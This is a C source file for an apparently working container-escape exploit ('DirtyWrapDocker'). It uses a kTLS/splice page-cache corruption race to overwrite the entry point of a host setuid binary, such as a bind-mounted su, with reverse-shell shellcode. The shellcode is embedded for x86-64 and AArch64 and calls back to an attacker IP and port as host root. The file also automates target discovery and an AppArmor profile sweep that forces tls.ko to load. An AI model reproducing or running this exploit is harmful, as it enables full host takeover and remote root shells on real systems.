// SPDX-License-Identifier: MIT
// Docker-escapee variant of DirtyWrap (C port of DirtyWrap.py).
//
// Same kTLS page-cache corruption primitive, retargeted for container escape:
//   1. You pass the path of a HOST-owned setuid binary that is visible from
//      inside the container (read-only bind mount / mounted host root, etc).
//      Only O_RDONLY access is needed - the splice path corrupts the shared
//      page cache without writing to the file or needing CAP_SYS_ADMIN.
//   2. Its page-cache pages are overwritten with a reverse-shell stub:
//      setuid(0) -> socket() -> connect(IP,PORT) -> dup2 x3 -> execve("/bin/sh")
//   3. When the HOST executes that binary (cron, admin sudo, a service
//      restart, ...), the stub runs as HOST root and calls back to you.
//
// The kernel page cache is shared between container and host, so the corrupted
// page is what the host executes. `echo 3 > /proc/sys/vm/drop_caches` restores
// the original file.
//
// Usage: DirtyWrapDocker [host_target] [attacker_ip] [attacker_port]
// Defaults below. For authorized testing only. Not executed here.

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <ctype.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <unistd.h>

// --- pinned Linux ABI constants (identical to the Python original) ----------
#define SOL_TCP       6
#define TCP_ULP       31
#define SOL_TLS       282
#define TLS_TX        1
#define MSG_MORE_OURS 0x8000
#define MSG_DONTWAIT_OURS 0x40
#define SPLICE_F_MORE 4

// --- configurable defaults -------------------------------------------------
#ifndef DEFAULT_TARGET
#define DEFAULT_TARGET "/host/usr/bin/su"   // host binary, bind-mounted in
#endif
#ifndef DEFAULT_IP
#define DEFAULT_IP "127.0.0.1"              // attacker listener
#endif
#ifndef DEFAULT_PORT
#define DEFAULT_PORT 4444
#endif

static const unsigned char tls_crypto_info[40] = { 0x03, 0x03, 0x33, 0 };

// Reverse-shell stub, assembled per target arch. Six 0xFD bytes are patched
// at runtime with the attacker port + IP. No other 0xFD occurs in either stub.
#if defined(__aarch64__)
// AArch64: setuid(146); socket(198); connect(203); dup3(24)x3; execve(221).
static unsigned char payload[] = {
    0x00, 0x00, 0x80, 0xd2, 0x48, 0x12, 0x80, 0xd2, 0x01, 0x00, 0x00, 0xd4,
    0x40, 0x00, 0x80, 0xd2, 0x21, 0x00, 0x80, 0xd2, 0x02, 0x00, 0x80, 0xd2,
    0xc8, 0x18, 0x80, 0xd2, 0x01, 0x00, 0x00, 0xd4, 0xf3, 0x03, 0x00, 0xaa,
    0x61, 0x03, 0x00, 0x10, 0x02, 0x02, 0x80, 0xd2, 0x68, 0x19, 0x80, 0xd2,
    0x01, 0x00, 0x00, 0xd4, 0xe0, 0x03, 0x13, 0xaa, 0x01, 0x00, 0x80, 0xd2,
    0x02, 0x00, 0x80, 0xd2, 0x08, 0x03, 0x80, 0xd2, 0x01, 0x00, 0x00, 0xd4,
    0xe0, 0x03, 0x13, 0xaa, 0x21, 0x00, 0x80, 0xd2, 0x02, 0x00, 0x80, 0xd2,
    0x08, 0x03, 0x80, 0xd2, 0x01, 0x00, 0x00, 0xd4, 0xe0, 0x03, 0x13, 0xaa,
    0x41, 0x00, 0x80, 0xd2, 0x02, 0x00, 0x80, 0xd2, 0x08, 0x03, 0x80, 0xd2,
    0x01, 0x00, 0x00, 0xd4, 0x83, 0x01, 0x00, 0x10, 0xff, 0x0f, 0x1f, 0xf8,
    0xe3, 0x0f, 0x1f, 0xf8, 0xe1, 0x03, 0x00, 0x91, 0xe0, 0x03, 0x03, 0xaa,
    0xe2, 0x03, 0x1f, 0xaa, 0xa8, 0x1b, 0x80, 0xd2, 0x01, 0x00, 0x00, 0xd4,
    0x02, 0x00, 0xfd, 0xfd, 0xfd, 0xfd, 0xfd, 0xfd, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
};
#else
// x86-64: setuid(105); socket(41); connect(42); dup2(33)x3; execve(59).
static unsigned char payload[] = {
    0x31,0xff,                          // xor edi,edi
    0x6a,0x69,0x58,0x0f,0x05,           // push 0x69; pop rax; syscall       -> setuid(0)
    0x31,0xd2,                          // xor edx,edx        (proto=0)
    0x6a,0x01,0x5e,                     // push 1; pop rsi    (SOCK_STREAM)
    0x6a,0x02,0x5f,                     // push 2; pop rdi    (AF_INET)
    0x6a,0x29,0x58,0x0f,0x05,           // push 41; pop rax; syscall        -> socket()
    0x89,0xc7,                          // mov edi,eax        (save fd)
    0x48,0x31,0xc0,                     // xor rax,rax
    0x50,0x50,                          // push rax; push rax (zeroed sockaddr_in[16])
    0x66,0xc7,0x04,0x24,0x02,0x00,      // mov word [rsp], 2 (sin_family)
    0x66,0xc7,0x44,0x24,0x02,0xfd,0xfd, // mov word [rsp+2], PORT   <-- patched
    0xc7,0x44,0x24,0x04,0xfd,0xfd,0xfd,0xfd, // mov dword [rsp+4], IP  <-- patched
    0x31,0xd2,                          // xor edx,edx
    0x6a,0x10,0x5a,                     // push 16; pop rdx  (addrlen)
    0x48,0x89,0xe6,                     // mov rsi,rsp
    0x6a,0x2a,0x58,0x0f,0x05,           // push 42; pop rax; syscall       -> connect()
    0x31,0xf6,                          // xor esi,esi        (fd -> 0)
    0x6a,0x21,0x58,0x0f,0x05,           // push 33; pop rax; syscall       -> dup2
    0x6a,0x01,0x5e,                     // push 1; pop rsi    (fd -> 1)
    0x6a,0x21,0x58,0x0f,0x05,           // dup2
    0x6a,0x02,0x5e,                     // push 2; pop rsi    (fd -> 2)
    0x6a,0x21,0x58,0x0f,0x05,           // dup2
    0x31,0xd2,                          // xor edx,edx        (envp=NULL)
    0x52,                               // push rdx           (argv terminator)
    0x48,0xb8,0x2f,0x62,0x69,0x6e,0x2f,0x73,0x68,0x00, // movabs rax,"/bin/sh\0"
    0x50,                               // push rax
    0x48,0x89,0xe7,                     // mov rdi,rsp        (filename)
    0x52,                               // push rdx           (NULL)
    0x57,                               // push rdi           (argv[0])
    0x48,0x89,0xe6,                     // mov rsi,rsp        (argv)
    0x6a,0x3b,0x58,0x0f,0x05            // push 59; pop rax; syscall       -> execve()
};
#endif
static int payload_len = (int)sizeof(payload);
static const char *target_path;

static void die(const char *msg) { perror(msg); exit(1); }

static void patch_stub(const char *ip, int port) {
#if !defined(__aarch64__)
    uint16_t p = htons((uint16_t)port);
#endif
    uint32_t a = inet_addr(ip);
    if (a == INADDR_NONE) {
        fprintf(stderr, "bad attacker IP: %s\n", ip);
        exit(1);
    }
    unsigned char rep[6];
#if defined(__aarch64__)
    // Raw sockaddr bytes: port in network order, then IP in network order.
    rep[0] = (unsigned char)(port >> 8);
    rep[1] = (unsigned char)(port & 0xff);
#else
    // x86 writes imm16 little-endian, so htons(port) gives network bytes.
    rep[0] = (unsigned char)(p & 0xff);
    rep[1] = (unsigned char)(p >> 8);
#endif
    rep[2] = (unsigned char)(a & 0xff);
    rep[3] = (unsigned char)((a >> 8) & 0xff);
    rep[4] = (unsigned char)((a >> 16) & 0xff);
    rep[5] = (unsigned char)((a >> 24) & 0xff);
    // Markers are patched one byte at a time (x86 has an opcode between the
    // port and IP fields; AArch64 keeps them contiguous but one pass covers both).
    int j = 0;
    for (int i = 0; i < payload_len && j < 6; i++) {
        if (payload[i] == 0xfd) payload[i] = rep[j++];
    }
    if (j != 6) {
        fprintf(stderr, "stub patch markers not found (%d/6)\n", j);
        exit(1);
    }
}

// --- target discovery: what is actually reachable from a container ----------
// Default Docker exposes only the image's own setuid binaries. A host binary is
// reachable only if something bind-mounts it in (common prefixes below), or if
// the container shares the host PID namespace (/proc/1/root points at the host).
#define MAX_CANDIDATES 64
typedef struct { char path[1024]; int host_side; } candidate_t;
static candidate_t cands[MAX_CANDIDATES];
static int ncands = 0;
static int host_target = 0;

static void add_candidate(const char *path, int host_side) {
    if (ncands >= MAX_CANDIDATES) return;
    for (int i = 0; i < ncands; i++)
        if (!strcmp(cands[i].path, path)) return;
    snprintf(cands[ncands].path, sizeof(cands[0].path), "%s", path);
    cands[ncands].host_side = host_side;
    ncands++;
}

static int valid_elf(const char *path) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return 0;
    char m[4];
    int ok = (read(fd, m, 4) == 4 && !memcmp(m, "\x7f" "ELF", 4));
    close(fd);
    return ok;
}

static int distinct_from_container_root(const char *p) {
    struct stat a, b;
    if (stat(p, &a) || stat("/", &b)) return 0;
    return !(a.st_dev == b.st_dev && a.st_ino == b.st_ino);
}

static void scan_suid_dir(const char *dir, int host_side) {
    DIR *d = opendir(dir);
    if (!d) return;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        char p[1024];
        snprintf(p, sizeof(p), "%s/%s", dir, e->d_name);
        struct stat st;
        if (lstat(p, &st) || !S_ISREG(st.st_mode)) continue;
        if (!(st.st_mode & S_ISUID) || st.st_uid != 0) continue;
        if (valid_elf(p)) add_candidate(p, host_side);
    }
    closedir(d);
}

static void discover_targets(void) {
    static const char *host_roots[] = {
        "/host", "/hostfs", "/hostroot", "/mnt/host", "/mnt/root",
        "/var/host", "/rootfs", "/hostbin", "/proc/1/root", NULL
    };
    static const char *subdirs[] = {
        "/usr/bin", "/bin", "/usr/sbin", "/sbin", NULL
    };
    for (int i = 0; host_roots[i]; i++) {
        if (!distinct_from_container_root(host_roots[i])) continue;
        for (int j = 0; subdirs[j]; j++) {
            char d[256];
            snprintf(d, sizeof(d), "%s%s", host_roots[i], subdirs[j]);
            scan_suid_dir(d, 1);
        }
    }
    // Always enumerate setuid ELF binaries from the image itself.
    for (int j = 0; subdirs[j]; j++) scan_suid_dir(subdirs[j], 0);

    fprintf(stderr, "[*] reachable setuid ELF targets (%d):\n", ncands);
    for (int i = 0; i < ncands; i++)
        fprintf(stderr, "    [%s] %s\n", cands[i].host_side ? "HOST" : "container", cands[i].path);
}

// --- shared state with the race-route helper thread -------------------------
static volatile int step = 0;
static unsigned char payload_box[16];
static int payload_box_len = 1;
static int sock_fd, sp_a_fd, sp_b_fd, pipe_r, pipe_w;
static uint64_t entry_off;

static void barrier(void) { __asm__ volatile("" ::: "memory"); }

static void *race_sender(void *arg) {
    (void)arg;
    for (;;) {
        if (step == 1) {
            send(sock_fd, payload_box, 1, MSG_MORE_OURS);
            barrier();
            step = 2;
        } else if (step == 3) {
            send(sock_fd, payload_box, (size_t)payload_box_len, MSG_MORE_OURS);
            barrier();
            step = 4;
        }
        sched_yield(); // approximates Python's frequent GIL switching
    }
    return NULL;
}

// Index of first payload byte not yet written, or -1 once fully written.
static int first_wrong_byte(int fd) {
    unsigned char cur[sizeof(payload)];
    ssize_t got = pread(fd, cur, sizeof(cur), (off_t)entry_off);
    if (got < 0) die("pread");
    for (int i = 0; i < payload_len; i++) {
        if (i >= (int)got || cur[i] != payload[i]) return i;
    }
    return -1;
}

// --- AppArmor-assisted tls.ko autoload ------------------------------------
// Ubuntu blocks unprivileged user namespaces for most AppArmor profiles. The
// original PoC used `aa-exec -p rpm unshare -Urn ip l a x type bond`: rpm is
// permitted to create a userns, and bonding depends on tls, so the kernel
// autoloads tls.ko. Here we try that, plain unshare, then every profile listed
// in AppArmor's sysfs interface (DIRTYWRAP_AA_AUTO=0 disables the sweep;
// DIRTYWRAP_AA_PROFILE=name1,name2 tries specific profiles first).
static int tls_loaded(void) {
    struct stat st;
    if (stat("/sys/module/tls", &st) == 0) return 1;
    FILE *f = fopen("/proc/modules", "r");
    if (f) {
        char line[512];
        while (fgets(line, sizeof(line), f))
            if (!strncmp(line, "tls ", 4)) { fclose(f); return 1; }
        fclose(f);
    }
    return 0;
}

static void print_aa_profile(void) {
    FILE *f = fopen("/proc/self/attr/current", "r");
    if (!f) return;
    char b[512];
    if (fgets(b, sizeof(b), f)) {
        b[strcspn(b, "\n")] = '\0';
        fprintf(stderr, "[*] AppArmor profile: %s\n", b);
    }
    fclose(f);
}

static int safe_profile(const char *p) {
    if (!p || !*p || strlen(p) > 128) return 0;
    for (const char *c = p; *c; c++)
        if (!isalnum((unsigned char)*c) && *c != '-' && *c != '_' && *c != '.' &&
            *c != '/' && *c != '+' && *c != '@') return 0;
    return 1;
}

static int try_autoload(const char *profile) {
    const char *base = "unshare -Urn ip l a x type bond 2>/dev/null";
    char cmd[1024];
    if (profile) {
        if (!safe_profile(profile)) return 0;
        snprintf(cmd, sizeof(cmd), "aa-exec -p %s %s 2>/dev/null", profile, base);
    } else {
        snprintf(cmd, sizeof(cmd), "%s", base);
    }
    int rc = system(cmd);
    (void)rc;
    return tls_loaded();
}

static void try_profiles_csv(const char *csv) {
    char buf[1024];
    snprintf(buf, sizeof(buf), "%s", csv);
    for (char *tok = strtok(buf, ","); tok; tok = strtok(NULL, ",")) {
        if (try_autoload(tok)) {
            fprintf(stderr, "[+] tls.ko autoloaded via aa-exec -p %s\n", tok);
            return;
        }
    }
}

static void autoload_tls(void) {
    if (tls_loaded()) return;
    print_aa_profile();

    const char *explicit = getenv("DIRTYWRAP_AA_PROFILE");
    if (explicit) {
        try_profiles_csv(explicit);
        if (tls_loaded()) return;
    }
    if (try_autoload("rpm")) {
        fprintf(stderr, "[+] tls.ko autoloaded via aa-exec -p rpm\n");
        return;
    }
    if (try_autoload(NULL)) {
        fprintf(stderr, "[+] tls.ko autoloaded via plain unshare\n");
        return;
    }
    const char *auto_mode = getenv("DIRTYWRAP_AA_AUTO");
    if (auto_mode && !strcmp(auto_mode, "0")) return;

    FILE *f = fopen("/sys/kernel/security/apparmor/profiles", "r");
    if (!f) {
        fprintf(stderr, "[!] AppArmor profile list unreadable; cannot auto-probe\n");
        return;
    }
    char line[512];
    int tried = 0;
    while (fgets(line, sizeof(line), f) && tried < 32) {
        char name[256];
        if (sscanf(line, "%255s", name) != 1 || !safe_profile(name)) continue;
        tried++;
        if (try_autoload(name)) {
            fprintf(stderr, "[+] tls.ko autoloaded via aa-exec -p %s\n", name);
            break;
        }
    }
    fclose(f);
    if (!tls_loaded())
        fprintf(stderr, "[!] no AppArmor profile allowed userns creation; tls.ko still missing\n");
}

// --- ELF64 helpers: map e_entry (vaddr) to the file offset to patch --------
static uint16_t rd16(const unsigned char *p) { return (uint16_t)(p[0] | (p[1] << 8)); }
static uint32_t rd32(const unsigned char *p) {
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}
static uint64_t rd64(const unsigned char *p) {
    return (uint64_t)rd32(p) | ((uint64_t)rd32(p + 4) << 32);
}

static int elf_entry_offset(int fd, uint64_t *out) {
    unsigned char h[64];
    if (pread(fd, h, sizeof(h), 0) != (ssize_t)sizeof(h)) return -1;
    if (memcmp(h, "\x7f" "ELF", 4) || h[4] != 2 || h[5] != 1) return -1;
    uint64_t entry = rd64(h + 24), phoff = rd64(h + 32);
    uint16_t phentsize = rd16(h + 54), phnum = rd16(h + 56);
    for (uint16_t i = 0; i < phnum; i++) {
        unsigned char ph[56];
        off_t at = (off_t)(phoff + (uint64_t)i * phentsize);
        if (pread(fd, ph, (size_t)phentsize, at) != (ssize_t)phentsize) continue;
        if (rd32(ph) != 1) continue;
        uint64_t off = rd64(ph + 8), vaddr = rd64(ph + 16), filesz = rd64(ph + 32);
        if (entry >= vaddr && entry < vaddr + filesz) {
            *out = off + (entry - vaddr);
            return 0;
        }
    }
    *out = entry;
    return 0;
}

int main(int argc, char **argv) {
    const char *ip = (argc > 2) ? argv[2]
                   : (getenv("ATTACKER_IP") ? getenv("ATTACKER_IP") : DEFAULT_IP);
    int port = (argc > 3) ? atoi(argv[3])
              : (getenv("ATTACKER_PORT") ? atoi(getenv("ATTACKER_PORT")) : DEFAULT_PORT);

    discover_targets();

    if (argc > 1 && argv[1][0] != '\0') {
        target_path = argv[1];              // explicit override
        for (int i = 0; i < ncands; i++)
            if (!strcmp(cands[i].path, target_path)) host_target = cands[i].host_side;
    } else {
        // No argument: /bin/su first (original behaviour), then auto-discovery.
        int chosen = -1;
        for (int i = 0; i < ncands; i++)
            if (!strcmp(cands[i].path, "/bin/su")) { chosen = i; break; }
        if (chosen < 0)
            for (int i = 0; i < ncands; i++) if (cands[i].host_side) { chosen = i; break; }
        if (chosen < 0) for (int i = 0; i < ncands; i++) { chosen = i; break; }
        if (chosen < 0) die("no accessible setuid ELF target found");
        target_path = cands[chosen].path;
        host_target = cands[chosen].host_side;
        if (!host_target)
            fprintf(stderr, "[!] %s is image-local; this escalates INSIDE the container only.\n"
                            "    Mount a host setuid binary (e.g. -v /usr/bin/su:/host/usr/bin/su:ro)\n"
                            "    or share the host PID namespace for a real escape.\n",
                    target_path);
    }
    patch_stub(ip, port);

    // --- open the HOST target and locate the code to overwrite --------------
    int target = open(target_path, O_RDONLY);
    if (target < 0) die("open host target");

    if (elf_entry_offset(target, &entry_off)) die("not a little-endian ELF64 target");

    // --- kTLS socket: loopback self-connect ---------------------------------
    sock_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (sock_fd < 0) die("socket");

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = 0;
    if (bind(sock_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) die("bind");
    socklen_t alen = sizeof(addr);
    if (getsockname(sock_fd, (struct sockaddr *)&addr, &alen) < 0) die("getsockname");
    if (connect(sock_fd, (struct sockaddr *)&addr, alen) < 0) die("connect");

    // Autoload tls.ko via bonding (best-effort: often blocked inside containers).
    autoload_tls(); // best-effort: AppArmor-assisted tls.ko autoload

    if (setsockopt(sock_fd, SOL_TCP, TCP_ULP, "tls", strlen("tls")) < 0) {
        if (errno == ENOENT)
            fprintf(stderr, "[!] 'tls' ULP is not registered: tls.ko is not loaded "
                            "(or CONFIG_TLS=n / kernel < 4.13).\n"
                            "    Check ON THE HOST: lsmod | grep tls ; modprobe tls\n");
        die("setsockopt TCP_ULP (is tls.ko loaded?)");
    }
    if (setsockopt(sock_fd, SOL_TLS, TLS_TX, tls_crypto_info, sizeof(tls_crypto_info)) < 0)
        die("setsockopt TLS_TX");

    // --- plumbing -----------------------------------------------------------
    int fds[2];
    if (pipe(fds) < 0) die("pipe");
    pipe_r = fds[0]; pipe_w = fds[1];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, fds) < 0) die("socketpair");
    sp_a_fd = fds[0]; sp_b_fd = fds[1];

    static unsigned char gadget_buf[4096];
    struct iovec gadget_iov = { .iov_base = gadget_buf, .iov_len = 1 };

    pthread_t tid;
    if (pthread_create(&tid, NULL, race_sender, NULL) != 0) die("pthread_create");

    // --- main overwrite loop ------------------------------------------------
    int deterministic = 1;
    int pos = first_wrong_byte(target);
    unsigned char *recv_buf = malloc(1 << 20);
    if (!recv_buf) die("malloc");

    while (pos >= 0) {
        size_t n = (size_t)(payload_len - pos);
        size_t room = 4096 - ((entry_off + pos) % 4096);
        if (n > room) n = room;

        if (deterministic) {
            if (lseek(target, (off_t)(entry_off + pos), SEEK_SET) == (off_t)-1) die("lseek");
            if (splice(target, NULL, pipe_w, NULL, n, 0) < 0) die("splice target");
            if (splice(pipe_r, NULL, sock_fd, NULL, n, SPLICE_F_MORE) < 0) die("splice to sock");
            if (send(sp_a_fd, "CCCCCCCCCCCCCCCC", 16, 0) < 0) die("send sp_a");
            if (splice(sp_b_fd, NULL, pipe_w, NULL, 16, 0) < 0) die("splice sp_b");
            if (splice(pipe_r, NULL, sock_fd, NULL, 16, SPLICE_F_MORE) < 0) die("splice adj");
            if (send(sock_fd, payload + pos, n, MSG_MORE_OURS) < 0) die("send payload");
        } else {
            if (n > 15) n = 15;
            size_t filler = 16 - n;
            payload_box[0] = 0x90;
            memcpy(payload_box + 1, payload + pos, n);
            payload_box_len = (int)(1 + n);

            barrier();
            step = 1;
            while (step != 2) { barrier(); sched_yield(); }
            if (send(sp_a_fd, "CCCCCCCCCCCCCCCC", filler, 0) < 0) die("send filler");
            if (lseek(target, (off_t)(entry_off + pos), SEEK_SET) == (off_t)-1) die("lseek race");
            if (splice(target, NULL, pipe_w, NULL, n, 0) < 0) die("splice target race");
            if (splice(sp_b_fd, NULL, pipe_w, NULL, filler, 0) < 0) die("splice sp_b race");
            if (vmsplice(pipe_w, &gadget_iov, 1, 0) < 0) die("vmsplice");
            barrier();
            step = 3;
            if (splice(pipe_r, NULL, sock_fd, NULL, n + filler + 1, 0) < 0) die("splice race to sock");
            while (step != 4) { barrier(); sched_yield(); }
            step = 0;
        }

        if (send(sock_fd, "Z", 1, 0) < 0) die("send flush");
        if (recv(sock_fd, recv_buf, (1 << 20), MSG_DONTWAIT_OURS) < 0) { /* nonblocking */ }

        int nxt = first_wrong_byte(target);
        if (deterministic && nxt == pos) deterministic = 0;
        pos = nxt;
    }

    free(recv_buf);
    pthread_cancel(tid);

    fprintf(stderr, "[+] %s page cache patched at offset %llu with callback %s:%d\n",
            target_path, (unsigned long long)entry_off, ip, port);
    if (host_target) {
        // The corrupted page is already live in the host's page cache; wait for
        // the host to execute the binary and trigger the callback as host root.
        fprintf(stderr, "[+] waiting for the HOST to execute it (cron/admin/service)...\n");
        for (;;) pause();
    }
    // Image-local target: exec it now to take root inside this container.
    execl(target_path, target_path, (char *)NULL);
    die("execl");
    return 1;
}
